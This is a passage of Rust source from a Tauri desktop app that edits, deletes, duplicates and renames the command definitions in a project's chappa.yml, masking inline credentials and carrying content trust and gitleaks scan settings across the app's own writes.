    #[serde(default = "default_true")]
    pub auto_start: bool,
    #[serde(default)]
    pub auto_restart: bool,
    #[serde(default)]
    pub restart_when_changed: Vec<String>,
    /// Ordered `[key, value]` pairs — NOT an object: Tauri deserializes
    /// arguments through `serde_json::Value`, whose map is a BTreeMap in this
    /// workspace (no `preserve_order`), so an object would arrive alphabetized
    /// and every save would reorder the file's env block.
    #[serde(default)]
    pub env: Vec<(String, String)>,
    /// The command's `notify:` (`null` = the app's setting). The editor
    /// always sends what its picker shows, so `null` removes the key.
    #[serde(default)]
    pub notify: Option<project_model::yml::ActivityNotice>,
    /// Makes the command a source (Settings ▸ Sources ▸ Add source). Left
    /// out, an edit keeps the command's `source:` as it is.
    #[serde(default)]
    pub source: Option<SourceDefDto>,
}

/// The `source:` options Add source writes: the shipped source it is, if
/// one, and its needs. Anything else is written by hand.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct SourceDefDto {
    #[serde(default)]
    pub shipped: Option<String>,
    #[serde(default)]
    pub needs: Vec<String>,
}

impl SourceDefDto {
    fn into_options(self) -> project_model::yml::SourceOptions {
        use stack_core::yaml::Value as YamlValue;
        let mut options = IndexMap::new();
        if let Some(name) = self
            .shipped
            .map(|n| n.trim().to_owned())
            .filter(|n| !n.is_empty())
        {
            options.insert("shipped".to_owned(), YamlValue::String(name));
        }
        let needs: Vec<YamlValue> = self
            .needs
            .into_iter()
            .map(|n| n.trim().to_owned())
            .filter(|n| !n.is_empty())
            .map(YamlValue::String)
            .collect();
        if !needs.is_empty() {
            options.insert("needs".to_owned(), YamlValue::Sequence(needs));
        }
        project_model::yml::SourceOptions { options }
    }
}

fn default_true() -> bool {
    true
}

impl ProcessDefDto {
    pub(crate) fn into_def(self) -> (String, ProcessDef) {
        // `UNCHANGED` markers pass through as values; `resolve_unchanged`
        // swaps the stored originals back in before anything is written.
        let working_dir = self
            .working_dir
            .map(|d| d.trim().to_owned())
            .filter(|d| !d.is_empty())
            .map(PathBuf::from);
        (
            self.name,
            ProcessDef {
                command: self.command.trim().into(),
                working_dir,
                auto_start: self.auto_start,
                auto_restart: self.auto_restart,
                restart_when_changed: self
                    .restart_when_changed
                    .into_iter()
                    .map(|g| g.trim().to_owned())
                    .filter(|g| !g.is_empty())
                    .collect(),
                env: self.env.into_iter().collect(),
                // Left out by the editor; `edit_process` carries the existing
                // value over, so an edit never strips a command's `source:`.
                source: self.source.map(SourceDefDto::into_options),
                unknown: IndexMap::new(),
                stop_grace: None,
                notify: self.notify,
            },
        )
    }
}

/// What the editor sends back for a masked value it did not replace: the
/// stored original is kept. The original never travels to the webview.
pub const UNCHANGED: &str = "\u{1}chappa:unchanged";

/// The command line as rows and the editor show it: secrets masked.
pub fn shown_command(command: &CommandLine) -> String {
    match command {
        CommandLine::Argv(words) => {
            project_model::words::join_words(&stack_core::credentials::mask_argv(words))
        }
        CommandLine::Shell(text) => stack_core::credentials::mask_line(text),
    }
}

/// One warning per command field of `chappa.yml` that looks like a
/// credential written inline: the file, the command and the field, never
/// the value.
pub fn inline_credential_warnings<'a>(
    defs: impl IntoIterator<Item = (&'a str, &'a ProcessDef)>,
) -> Vec<String> {
    defs.into_iter()
        .flat_map(|(name, def)| {
            masked_fields(def).into_iter().map(move |field| {
                format!(
                    "{}: command `{name}` field `{field}` looks like a credential written inline; {}",
                    project_model::yml::CHAPPA_YML_NAME,
                    stack_core::credentials::ADVICE
                )
            })
        })
        .collect()
}

/// Which of a definition's values are shown masked: `"command"` and each
/// masked env key. The editor offers a Replace field for each.
pub fn masked_fields(def: &ProcessDef) -> Vec<String> {
    let mut out = Vec::new();
    if shown_command(&def.command) != def.command.display() {
        out.push("command".to_owned());
    }
    for (k, v) in &def.env {
        if stack_core::credentials::mask_env(k, v) != *v {
            out.push(format!("env.{k}"));
        }
    }
    out
}

/// Put the stored originals back where the editor sent [`UNCHANGED`].
pub(crate) fn resolve_unchanged(
    def: &mut ProcessDef,
    existing: Option<&ProcessDef>,
) -> Result<(), String> {
    let missing = || {
        "a masked value was kept, but the command it belongs to is gone; enter it again".to_owned()
    };
    if def.command == CommandLine::Shell(UNCHANGED.to_owned()) {
        def.command = existing.ok_or_else(missing)?.command.clone();
    }
    for (k, v) in def.env.iter_mut() {
        if v == UNCHANGED {
            *v = existing
                .and_then(|e| e.env.get(k))
                .cloned()
                .ok_or_else(missing)?;
        }
    }
    Ok(())
}

/// `Edit command…` (`original_name = Some`) or `+ Add command` (`None`).
/// Returns the project's rows after the reload (empty when it is not open —
/// the file was still written).
///
/// The project file is unconditional — edits run through
/// `project_model::native::mutate` (draft from the file as on disk →
/// validate → backwrite chappa.yml, creating it on the first added command),
/// then reload through the diffing path.
#[tauri::command]
pub fn save_project_process(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    original_name: Option<String>,
    def: ProcessDefDto,
) -> Result<Vec<ProjectProcessDto>, String> {
    let mut inner = projects.store()?;
    save_definition_locked(&mut inner, id, original_name.as_deref(), def)
        .map_err(|e| refused_write(&mut inner, &registry, &app, projects.arc(), id, e))?;
    reload_locked(&mut inner, &registry, &app, projects.arc(), id);
    Ok(process_dtos(&inner, id))
}

impl Projects {
    /// The definition half of `Edit command…` / `+ Add command`: the project
    /// file is written and the trust carried exactly as the editor's save
    /// does, without the reload of an open project's rows (which needs the
    /// window; the file watcher brings it).
    pub fn save_process_definition(
        &self,
        id: u32,
        original_name: Option<&str>,
        def: ProcessDefDto,
    ) -> Result<(), String> {
        let mut inner = self.store()?;
        save_definition_locked(&mut inner, id, original_name, def)
    }
}

/// Write one editor save to the project file and carry trust across it.
///
/// The draft is `chappa.yml` as it is on disk (the rows the person sees are
/// read from it), so a command added there outside the app can be edited,
/// and an edit of another command never writes an older set back over it.
///
/// Trust is not widened by a save: when the content on disk is not trusted
/// (an external edit waiting for its prompt), the written content is not
/// trusted either, and nothing it defines can start until the person
/// answers the prompt for it. When it is trusted, the draft is pinned to
/// exactly the content judged, so an edit landing in between is refused
/// rather than written and trusted as the app's own.
fn save_definition_locked(
    inner: &mut Inner,
    id: u32,
    original_name: Option<&str>,
    def: ProcessDefDto,
) -> Result<(), String> {
    refuse_while_load_error(inner, id)?;
    let (name, def) = def.into_def();
    let was_trusted = trusted_snapshot(inner, id);
    let base = was_trusted.as_ref().map(|s| s.file_hash.clone());
    project_model::native::mutate(inner.store.as_mut().unwrap(), id, base.as_deref(), |defs| {
        let mut def = def;
        resolve_unchanged(&mut def, original_name.and_then(|old| defs.get(old)))?;
        match original_name {
            Some(old) => project_model::native::edit_process(defs, old, &name, def),
            None => project_model::native::add_process(defs, &name, def),
        }
    })?;
    // A rename is a key move in the file, so it is a key move
    // in the runtime too — the live terminal, panel and status carry across
    // under the new name instead of the reload reading remove+add and killing
    // the process. The chappa-side override record moves with it.
    if let Some(old) = original_name.filter(|old| *old != name) {
        move_runtime_on_rename(inner, id, old, &name);
    }
    trust_own_write(inner.store.as_mut().unwrap(), id, was_trusted.as_ref());
    Ok(())
}

/// `Delete command "<name>"`. The project file is written FIRST — `mutate`
/// can still refuse (fresh load failed, name gone, backup/rename error) and a
/// refused delete must not have killed anything. Then the
/// running process, if any, is stopped under the lock (like `stop_process`),
/// and its chappa-side override record is pruned.
#[tauri::command]
pub fn delete_project_process(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    name: String,
) -> Result<Vec<ProjectProcessDto>, String> {
    projects.delete_process(&app, &registry, id, &name)
}

impl Projects {
    /// The delete behind the editor's command and a record removal (a
    /// command record IS its definition). The command's record state and its
    /// run history go with it.
    pub fn delete_process(
        &self,
        app: &AppHandle,
        registry: &Registry,
        id: u32,
        name: &str,
    ) -> Result<Vec<ProjectProcessDto>, String> {
        let mut inner = self.store()?;
        refuse_while_load_error(&inner, id)?;
        let was_trusted = trusted_snapshot(&inner, id);
        let base = was_trusted.as_ref().map(|s| s.file_hash.clone());
        project_model::native::mutate(inner.store.as_mut().unwrap(), id, base.as_deref(), |defs| {
            project_model::native::remove_process(defs, name)
        })
        .map_err(|e| refused_write(&mut inner, registry, app, self.arc(), id, e))?;
        // Refused deletes never reach here, so the process is only stopped once
        // the definition is actually gone — delete still stops a running process.
        stop_locked(&mut inner, registry, app, id, name);
        if let Some(record_id) = inner.store.as_ref().unwrap().command_record_id(id, name) {
            if let Err(e) = inner.ledger.delete_records(&[record_id]) {
                log::warn!("delete `{name}`: run history not pruned: {e}");
            }
        }
        if let Err(e) = inner
            .store
            .as_mut()
            .unwrap()
            .remove_process_override(id, name)
        {
            log::warn!("delete `{name}`: override record not pruned: {e}");
        }
        after_own_write(&mut inner, registry, app, self.arc(), id, was_trusted);
        Ok(process_dtos(&inner, id))
    }

    /// The frontend's start (a frames channel in hand) for a record start.
    pub fn start_with_frames(
        &self,
        app: &AppHandle,
        registry: &Registry,
        id: u32,
        name: String,
        frames: Channel<InvokeResponseBody>,
    ) -> Result<TermId, ControlError> {
        start_process(app, registry, self, id, name, frames)
    }
}

/// `Duplicate to ▸` (one name) / `Duplicate all commands to ▸` (`names`
/// EMPTY = every command of the source as its file holds it now — a UI
/// snapshot of names can lag an external edit and must not fail the whole
/// batch). Definitions are read FRESH from the source's project file and
/// written ONLY to the target's; the source project is not touched.
/// `target == source` is the same-project copy (` copy` suffix). Returns the
/// TARGET's rows when it is open (it hot-reloads).
#[tauri::command]
pub fn duplicate_project_processes(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    source_id: u32,
    names: Vec<String>,
    target_id: u32,
) -> Result<Vec<ProjectProcessDto>, String> {
    let mut inner = projects.store()?;
    duplicate_definitions_locked(&mut inner, source_id, names, target_id)
        .map_err(|e| refused_write(&mut inner, &registry, &app, projects.arc(), target_id, e))?;
    reload_locked(&mut inner, &registry, &app, projects.arc(), target_id);
    Ok(process_dtos(&inner, target_id))
}

impl Projects {
    /// The definition half of `Duplicate to ▸`: the target's project file is
    /// written and its trust carried exactly as the menu action does,
    /// without the reload of an open target's rows.
    pub fn duplicate_process_definitions(
        &self,
        source_id: u32,
        names: Vec<String>,
        target_id: u32,
    ) -> Result<(), String> {
        let mut inner = self.store()?;
        duplicate_definitions_locked(&mut inner, source_id, names, target_id)
    }
}

/// The source project's definitions as its `chappa.yml` holds them now (the
/// rows the person picked from), and whether that content is trusted. No
/// file: no commands.
fn source_definitions(
    inner: &Inner,
    id: u32,
) -> Result<(IndexMap<String, ProcessDef>, bool), String> {
    let store = inner.store.as_ref().unwrap();
    let root = store
        .get(id)
        .map(|p| p.path.clone())
        .ok_or_else(|| format!("no such project: {id}"))?;
    if !root.join(project_model::yml::CHAPPA_YML_NAME).exists() {
        return Ok((IndexMap::new(), false));
    }
    let (yml, file_hash) = ProjectYml::load_with_trust_hash(&root).map_err(|e| {
        format!(
            "cannot read {} of project {id}: {e}",
            project_model::yml::CHAPPA_YML_NAME
        )
    })?;
    let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
    let scan = ScanConfigSource::of(&root, &yml);
    let scripts = crate::stack_trust::command_scripts(&root, &yml.processes);
    let hash = crate::stack_trust::project_trust_hash(&file_hash, &stacks, scan.as_ref(), &scripts);
    Ok((yml.processes, trusted_content(store, id, &hash)))
}

/// Copy commands into the target's project file. A copy of a command the
/// person has not trusted where it came from is not trusted where it
/// lands: the target's trust is carried across the write only when the
/// source content is trusted too.
fn duplicate_definitions_locked(
    inner: &mut Inner,
    source_id: u32,
    names: Vec<String>,
    target_id: u32,
) -> Result<(), String> {
    refuse_while_load_error(inner, target_id)?;
    // Source = its project file as on disk, the same rows the person picked
    // from. Definitions are written ONLY to the target.
    let (source_processes, source_trusted) = source_definitions(inner, source_id)?;
    let names: Vec<String> = if names.is_empty() {
        source_processes.keys().cloned().collect()
    } else {
        names
    };
    let defs: Vec<(String, ProcessDef)> = names
        .iter()
        .map(|n| {
            source_processes
                .get(n)
                .map(|d| (n.clone(), d.clone()))
                .ok_or_else(|| format!("no command named `{n}` in project {source_id}"))
        })
        .collect::<Result<_, _>>()?;
    if defs.is_empty() {
        return Err("nothing to duplicate".to_owned());
    }
    let was_trusted = trusted_snapshot(inner, target_id).filter(|_| source_trusted);
    let base = was_trusted.as_ref().map(|s| s.file_hash.clone());
    // The write always backwrites the target's chappa.yml.
    project_model::native::mutate(
        inner.store.as_mut().unwrap(),
        target_id,
        base.as_deref(),
        |out| {
            for (name, repro) in &defs {
                project_model::native::duplicate_process(out, name, repro.clone())?;
            }
            Ok(())
        },
    )?;
    trust_own_write(
        inner.store.as_mut().unwrap(),
        target_id,
        was_trusted.as_ref(),
    );
    Ok(())
}

/// `Add to favorites` / its removal — projects.json only, NEVER the yml.
#[tauri::command]
pub fn set_process_favorite(
    projects: State<'_, Projects>,
    project_id: u32,
    process_name: String,
    favorite: bool,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    inner
        .store
        .as_mut()
        .unwrap()
        .set_process_favorite(project_id, &process_name, favorite)
}

/// `Disable automatic renaming` — projects.json only, NEVER the yml. The
/// frontend reads the flag off the process DTO and drops OSC title events
/// for that process's terminal.
#[tauri::command]
pub fn set_process_auto_rename(
    projects: State<'_, Projects>,
    project_id: u32,
    process_name: String,
    disabled: bool,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    inner
        .store
        .as_mut()
        .unwrap()
        .set_process_auto_rename_disabled(project_id, &process_name, disabled)
}

/// The project's override of "scan for secrets before launching an agent":
/// `true` / `false`, or `null` to follow the app setting. projects.json only.
#[tauri::command]
pub fn set_project_secret_scan(
    projects: State<'_, Projects>,
    project_id: u32,
    enabled: Option<bool>,
) -> Result<(), String> {
    let mut inner = projects.store()?;
    inner
        .store
        .as_mut()
        .unwrap()
        .set_secret_scan(project_id, enabled)
}

/// "Never write while a load error is outstanding." The write-back re-checks
/// by loading fresh; this is the early, cheaper refusal with the recorded
/// reason.
/// Tell the person the project list could not be read: it was left as it
/// is (a copy kept beside it), and projects cannot be added or changed
/// until it reads again.
fn show_load_error(app: &AppHandle, why: String) {
    use tauri_plugin_dialog::{DialogExt, MessageDialogKind};
    app.dialog()
        .message(why)
        .title("The project list could not be read")
        .kind(MessageDialogKind::Error)
        .show(|_| {});
}

fn refuse_while_load_error(inner: &Inner, id: u32) -> Result<(), String> {
    let root = inner
        .store
        .as_ref()
        .and_then(|s| s.get(id))
        .map(|p| p.path.clone());
    if let Some(why) = root.and_then(|r| project_model::native::folder_unavailable(&r)) {
        return Err(why);
    }
    match inner.runtimes.get(&id).and_then(|r| r.load_error.as_ref()) {
        Some(e) => Err(format!(
            "{} is not loadable, refusing to write: {e}",
            project_model::yml::CHAPPA_YML_NAME
        )),
        None => Ok(()),
    }
}

/// What the trusted content was made of, read before an own write so
/// `after_own_write` can carry trust across exactly that edit.
pub(crate) struct TrustSnapshot {
    /// The content hash of the project file judged trusted: the write drafts
    /// from exactly this content or not at all.
    file_hash: String,
    /// The stack definitions as they were trusted.
    stacks: Vec<crate::stack_trust::StackSource>,
    /// The project's gitleaks config as it was trusted.
    scan: Option<ScanConfigSource>,
    /// The commands' files as they were trusted.
    scripts: stack_core::content_trust::ContentSet,
}

/// The parts of the content ON DISK right now when it is the trusted
/// content, `None` when it is not (or cannot be read).
fn trusted_snapshot(inner: &Inner, id: u32) -> Option<TrustSnapshot> {
    let store = inner.store.as_ref().unwrap();
    let root = store.get(id).map(|p| p.path.clone())?;
    let (yml, file_hash, bytes) = ProjectYml::load_with_bytes(&root).ok()?;
    let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
    let scan = ScanConfigSource::of(&root, &yml);
    let scripts = crate::stack_trust::command_scripts(&root, &yml.processes);
    let hash = crate::stack_trust::project_trust_hash(
        &project_model::yml::trust_file_hash(&bytes),
        &stacks,
        scan.as_ref(),
        &scripts,
    );
    trusted_content(store, id, &hash).then_some(TrustSnapshot {
        file_hash,
        stacks,
        scan,
        scripts,
    })
}

/// A refused write-back, before it propagates to the caller's modal: the
/// concurrent-change refusal (the guard in `writeback::apply`) additionally
/// fires the reload NOW — the watcher would catch the external edit
/// within its debounce anyway, but the rail should already show the file's
/// version when the "changed on disk" message is on screen. Other refusal
/// reasons (name clash, containment, load error) reload nothing.
fn refused_write(
    inner: &mut Inner,
    registry: &Registry,
    app: &AppHandle,
    projects: Arc<Mutex<Inner>>,
    id: u32,
    err: String,
) -> String {
    if err == writeback::CHANGED_ON_DISK {
        reload_locked(inner, registry, app, projects, id);
    }
    err
}

/// After a successful write-back: re-trust the new content when the old was
/// trusted (this edit is the user's own — re-arming the gate for it would be
/// noise), then reload through the diffing path. Reload failures are logged,
/// not propagated: the write succeeded and the watcher will retry.
fn after_own_write(
    inner: &mut Inner,
    registry: &Registry,
    app: &AppHandle,
    projects: Arc<Mutex<Inner>>,
    id: u32,
    was_trusted: Option<TrustSnapshot>,
) {
    trust_own_write(inner.store.as_mut().unwrap(), id, was_trusted.as_ref());
    reload_locked(inner, registry, app, projects, id);
}

/// The app's own write to a project whose content was trusted before is
/// trusted too (the user made it in the app); one to an untrusted project
/// stays untrusted, so the next reload still asks.
///
/// What is trusted is what the app WROTE (the content hash of the bytes it
/// wrote) together with the stack definitions and gitleaks config as they
/// were trusted before the write, never a fresh read of the folder: an
/// edit that lands on disk during the write (another writer, or an agent
/// changing a stack definition at that moment) is not trusted by it. When
/// the stack definitions the new commands name are not the ones the
/// snapshot holds (a command now names another stack, or a definition
/// changed meanwhile), nothing is carried over and the prompt asks. The
/// same for the files the commands run: an edit that makes a
/// command run a file the trust did not cover (or covered with other
/// bytes) asks, since nobody reviewed that file by typing its name.
fn trust_own_write(store: &mut ProjectStore, id: u32, was_trusted: Option<&TrustSnapshot>) {
    let Some(snapshot) = was_trusted else {
        return;
    };
    let (Some(root), Some(written)) = (
        store.get(id).map(|p| p.path.clone()),
        store.last_written(id).map(str::to_owned),
    ) else {
        return;
    };
    let defs = store.process_defs(id);
    let stacks_now = crate::stack_trust::stack_sources(&root, &defs);
    let same_stacks = stacks_now.len() == snapshot.stacks.len()
        && stacks_now
            .iter()
            .zip(&snapshot.stacks)
            .all(|(a, b)| a.name == b.name && a.hash() == b.hash());
    if !same_stacks || crate::stack_trust::command_scripts(&root, &defs) != snapshot.scripts {
        return;
    }
    let tail = crate::stack_trust::HashTail::project(
        &snapshot.stacks,
        snapshot.scan.as_ref(),
        &snapshot.scripts,
    );
    let hash = tail.hash(&written);
    if store.mark_trusted(id, hash).is_ok() {
        // What was kept follows the app's own edit, so the next prompt
        // names only changes made elsewhere.
        crate::trust_prompt::keep(
            &root,
            crate::trust_prompt::PROJECT_RECORD,
            &crate::trust_prompt::content_of(&defs, &snapshot.stacks, &snapshot.scripts),
        );
        // The text as it is on disk now: a later prompt uses it only if it
        // gives the hash just recorded (another write landing meanwhile
        // leaves no usable copy, never a wrong one).
        if let Ok(bytes) = std::fs::read(root.join(project_model::yml::CHAPPA_YML_NAME)) {
            crate::trust_prompt::keep_text(
                &root,
                crate::trust_prompt::PROJECT_TEXT_RECORD,
                &bytes,
                &tail,
            );
        }
        let text = snapshot
            .scan
            .as_ref()
            .and_then(|s| s.text().map(str::to_owned));
        let _ = store.set_trusted_scan_config(id, text);
    }
}

/// A rename is a KEY MOVE in the process source, so it is a
/// key move in the runtime too — the live terminal, panel and status carry
/// across under the new name instead of the reload reading remove+add and
/// killing the process. The chappa-side override record moves with it under
/// the same lock. Used by `save_project_process` in BOTH sync regimes (the
/// move is source-agnostic).
fn move_runtime_on_rename(inner: &mut Inner, id: u32, old: &str, new: &str) {
    if old == new {
        return;
    }
    if let Some(runtime) = inner.runtimes.get_mut(&id) {
        if let Some(idx) = runtime.processes.get_index_of(old) {
            let (_, proc) = runtime.processes.shift_remove_index(idx).unwrap();
            runtime.processes.insert(new.to_owned(), proc);
            let last = runtime.processes.len() - 1;
            runtime.processes.move_index(last, idx);
        }
    }
    if let Err(e) = inner
        .store
        .as_mut()
        .unwrap()
        .rename_process_override(id, old, new)
    {
        log::warn!("rename `{old}` -> `{new}`: override record not moved: {e}");
    }
}

/// The stop half, callable while the caller already holds the lock. A
/// process that is not open / not live is a no-op (measured, 0.7.1).
fn stop_locked(inner: &mut Inner, registry: &Registry, app: &AppHandle, id: u32, name: &str) {
    let sources = inner.sources.clone();
    let Some(runtime) = inner.runtimes.get_mut(&id) else {
        return;
    };
    let root = runtime.root.clone();
    let Some(proc) = runtime.processes.get_mut(name) else {
        return;
    };
    let status = proc.lifecycle.on(ProcessEvent::Stop, now_ms());
    proc.generation += 1;
    // Closed at once, whatever a clean stop was doing (its own end then
    // finds the terminal gone and leaves the row as this left it).
    proc.stopping = false;
    if let Some(term_id) = proc.term_id.take() {
        registry.close(term_id);
        source_gone(&sources, &root, name, &proc.def, "was stopped");
    }
    let exit_code = proc.exit_code;
    inner.notify_changed();
    emit_status(app, id, name, status, exit_code, None);
}

/// The last lines a source's terminal shows after its process exited (its
/// error output and normal output are one stream there), bounded.
pub(crate) fn source_exit_tail(registry: &Registry, term_id: TermId) -> crate::sources::OutputTail {
    let rows = registry
        .handle(term_id)
        .map(|handle| handle.dump_text(crate::sources::start_exit::EXIT_TAIL_LINES * 2))
        .unwrap_or_default();
    crate::sources::OutputTail::from_rows(rows)
}

/// Tell the source registry that a `source:` command's process is gone, so
/// its source reads "down" (payloads kept) until the next start. A no-op
/// for ordinary commands.
fn source_gone(sources: &Sources, root: &Path, name: &str, def: &ProcessDef, reason: &str) {
    if def.is_source() {
        sources.process_gone(root, name, reason);
    }
}

/// The `source:` commands among `before` that are no longer declared as
/// sources: `still_source(name)` is false (the command is gone, or kept
/// without the `source:` key). Each name once, in order.
fn undeclared_sources<'a>(
    before: impl IntoIterator<Item = (&'a str, &'a ProcessDef)>,
    still_source: impl Fn(&str) -> bool,
) -> Vec<String> {
    let mut gone: Vec<String> = Vec::new();
    for (name, def) in before {
        if def.is_source() && !still_source(name) && !gone.iter().any(|g| g == name) {
            gone.push(name.to_owned());
        }
    }
    gone
}

/// After a change to the project at `root` that stopped declaring the
/// launched sources `gone`: each leaves the registry, its kept record still
/// in force ([`Sources::undeclare_launched`]). When the content now loaded
/// is `trusted` (by hash, which includes the app's own writes to a project
/// that was trusted before), the records of every source it does not
/// declare go now ([`Sources::content_trusted`]; `declared` = its `source:`
/// commands); otherwise they wait for the trust answer.
fn settle_undeclared(
    sources: &Sources,
    root: &Path,
    gone: Vec<String>,
    trusted: bool,
    declared: &[String],
) {
    for name in gone {
        sources.undeclare_launched(root, &name);
    }
    if trusted {
        sources.content_trusted(root, declared);
    }
}

/// The rows of an OPEN project (empty when it is not open).
fn process_dtos(inner: &Inner, id: u32) -> Vec<ProjectProcessDto> {
    let Some(runtime) = inner.runtimes.get(&id) else {
        return Vec::new();
    };
    // No unwrap under the lock (the control surface reaches this too): an
    // uninitialized or already-removed store just means no overrides to fold in.
    let overrides = inner
        .store
        .as_ref()
        .and_then(|store| store.get(id))
        .and_then(|p| p.process_overrides.as_ref());
    runtime
        .processes
        .iter()
        .map(|(name, p)| ProjectProcessDto::from_process(name, p, overrides))
        .collect()
}

/// A never-started runtime for one definition (open + reload's "added").
fn fresh_runtime(root: &Path, def: ProcessDef) -> ProcessRuntime {
    let (watcher, watcher_rx) = watcher_for(root, &def);
    ProcessRuntime {
        def,
        lifecycle: Lifecycle::new(),
        term_id: None,
        exit_code: None,
        backoff: RestartBackoff::new(),
        channel: None,
        watcher,
        watcher_rx,
        watcher_started: false,
        spawned_at: Instant::now(),
        generation: 0,
        trusted_definition: None,
        scan_config: ProjectScanConfig::None,
        stopping: false,
        restarting: None,
    }
}

/// Remove secret-scan scratch a crashed scan left behind (hard links to
/// scanned files): in the scratch folder, and under each project's work
/// folder where older versions kept it. Off the startup path.
fn sweep_scan_scratch(roots: Vec<PathBuf>) {
    std::thread::spawn(move || {
        let scratch = stack_core::gate_store::GateStore::installed()
            .and_then(|s| s.scratch_dir())
            .ok();
        for work in roots
            .iter()
            .map(|root| root.join(crate::secret_scan::LEGACY_WORK_DIR))
            .chain(scratch)
        {
            let removed =
                stack_core::workdir::sweep_stale_scratch(&work, stack_core::workdir::STALE_AFTER);
            if !removed.is_empty() {
                log::info!(
                    "[secret-scan] removed {} stale scratch entries under {}",
                    removed.len(),
                    work.display()
                );
            }
        }
    });
}

/// Record the definition hashes of trusted content on the stack-runner
/// commands. The names of runners already live whose hash changed: the
/// caller starts them again so they run under the new one.
fn trust_stack_definitions(
    processes: &mut IndexMap<String, ProcessRuntime>,
    stacks: &[crate::stack_trust::StackSource],
) -> Vec<String> {
    let mut relaunch = Vec::new();
    for s in stacks {
        let Some(proc) = processes.get_mut(&s.name) else {
            continue;
        };
        let hash = s.runnable_hash();
        if proc.trusted_definition != hash {
            if is_live(proc) {
                relaunch.push(s.name.clone());
            }
            proc.trusted_definition = hash;
        }
    }
    relaunch
}

/// The project's own gitleaks config as the gates get it next: from what
/// is on disk (`now`) when the content is `trusted`; while it is not, a
/// config pinned before stays pinned at its old hash (the scans see the
/// file differ and fall back, with the banner), and anything else is named
/// as not used.
fn next_scan_pin(
    prev: &ProjectScanConfig,
    now: Option<&ScanConfigSource>,
    trusted: bool,
) -> ProjectScanConfig {
    match (trusted, prev) {
        (true, _) => now.map_or(ProjectScanConfig::None, |s| s.pinned(true)),
        (false, ProjectScanConfig::Trusted { .. }) => prev.clone(),
        (false, _) => now.map_or(ProjectScanConfig::None, |s| s.pinned(false)),
    }
}

/// Give every stack runner of the project `pin` for its next launch. The
/// names of live runners whose value changed: the caller starts them again.
fn pin_scan_config(
    processes: &mut IndexMap<String, ProcessRuntime>,
    pin: &ProjectScanConfig,
) -> Vec<String> {
    let mut relaunch = Vec::new();
    for (name, proc) in processes.iter_mut() {
        if !crate::stack_trust::is_stack_serve(&proc.def) || proc.scan_config == *pin {
            continue;
        }
        if is_live(proc) {
            relaunch.push(name.clone());
        }
        proc.scan_config = pin.clone();
    }
    relaunch
}

/// The text of the project's own config to keep with a trust record (for
/// the next prompt's diff), from what is on disk.
fn scan_config_text_on_disk(root: &Path) -> Option<String> {
    let yml = ProjectYml::load_result(root).ok()?;
    ScanConfigSource::of(root, &yml).and_then(|s| s.text().map(str::to_owned))
}

/// Trust `hash` for project `id` and keep the config text that goes with
/// it.
fn mark_trusted_with_config(
    store: &mut ProjectStore,
    id: u32,
    root: &Path,
    hash: String,
) -> Result<(), String> {
    store.mark_trusted(id, hash)?;
    store.set_trusted_scan_config(id, scan_config_text_on_disk(root))
}

/// A watcher on the project's own gitleaks config, reloading the project
/// (and so re-prompting) when it changes. `prev` is kept when it already
/// watches that file. `None` without an app (tests) or without a file to
/// watch.
fn scan_config_watcher_for(
    app: Option<AppHandle>,
    projects: Arc<Mutex<Inner>>,
    registry: Registry,
    id: u32,
    prev: Option<(PathBuf, RestartWatcher)>,
    pin: &ProjectScanConfig,
) -> Option<(PathBuf, RestartWatcher)> {
    let app = app?;
    let (path, _) = pin.args()?;
    if !path.is_absolute() {
        return None;
    }
    if let Some((p, w)) = prev {
        if p == path {
            return Some((p, w));
        }
    }
    let dir = path.parent()?.to_path_buf();
    let name = path.file_name()?.to_string_lossy().into_owned();
    let matcher = ChangeMatcher::new(dir.clone(), &[glob_literal(&name)]);
    let (watcher, rx) =
        RestartWatcher::start_with_mode(dir, matcher, RecursiveMode::NonRecursive).ok()?;
    start_yml_reload_consumer(projects, registry, app, id, rx);
    Some((path.to_path_buf(), watcher))
}

/// `name` as a glob matching only itself.
fn glob_literal(name: &str) -> String {
    name.chars()
        .map(|c| match c {
            '*' | '?' | '[' | ']' | '{' | '}' => format!("[{c}]"),
            c => c.to_string(),
        })
        .collect()
}

/// Whether `proc` is running (or starting) in a terminal.
fn is_live(proc: &ProcessRuntime) -> bool {
    proc.term_id.is_some()
        && matches!(
            proc.lifecycle.status(),
            ProcessStatus::Starting | ProcessStatus::Running
        )
}

/// The live stack runners of every open project, by project, in a stable
/// order.
fn live_stack_runners(runtimes: &HashMap<u32, ProjectRuntime>) -> Vec<(u32, Vec<String>)> {
    let mut out: Vec<(u32, Vec<String>)> = runtimes
        .iter()
        .map(|(id, rt)| {
            let names = rt
                .processes
                .iter()
                .filter(|(_, p)| crate::stack_trust::is_stack_serve(&p.def) && is_live(p))
                .map(|(n, _)| n.clone())
                .collect::<Vec<_>>();
            (*id, names)
        })
        .filter(|(_, names)| !names.is_empty())
        .collect();
    out.sort_by_key(|(id, _)| *id);
    out
}

/// The stack runners of an open project (`command` alone when named), with
/// the definition hash each was launched under.
fn stack_runners_of(
    rt: &ProjectRuntime,
    command: Option<&str>,
) -> Vec<(ProcessDef, Option<String>)> {
    rt.processes
        .iter()
        .filter(|(n, p)| {
            command.is_none_or(|c| c == n.as_str()) && crate::stack_trust::is_stack_serve(&p.def)
        })
        .map(|(_, p)| (p.def.clone(), p.trusted_definition.clone()))
        .collect()
}

/// [`Projects::stack_refusal`] over what it copied out: an open project's
/// runners are judged by the hash each was launched under; a project that
/// is not open by its stored trust (`is_trusted`) against what is on disk.
fn stack_refusal_of(
    root: &Path,
    open: Option<&[(ProcessDef, Option<String>)]>,
    command: Option<&str>,
    is_trusted: impl FnOnce(&str) -> bool,
) -> Option<String> {
    match open {
        Some(runners) => runners
            .iter()
            .find_map(|(def, trusted)| crate::stack_trust::refusal(root, def, trusted.as_deref())),
        None => {
            let (yml, file_hash) = ProjectYml::load_with_trust_hash(root).ok()?;
            let stacks = crate::stack_trust::stack_sources(root, &yml.processes);
            if !stacks.iter().any(|s| command.is_none_or(|c| c == s.name)) {
                return None;
            }
            let hash = crate::stack_trust::project_trust_hash(
                &file_hash,
                &stacks,
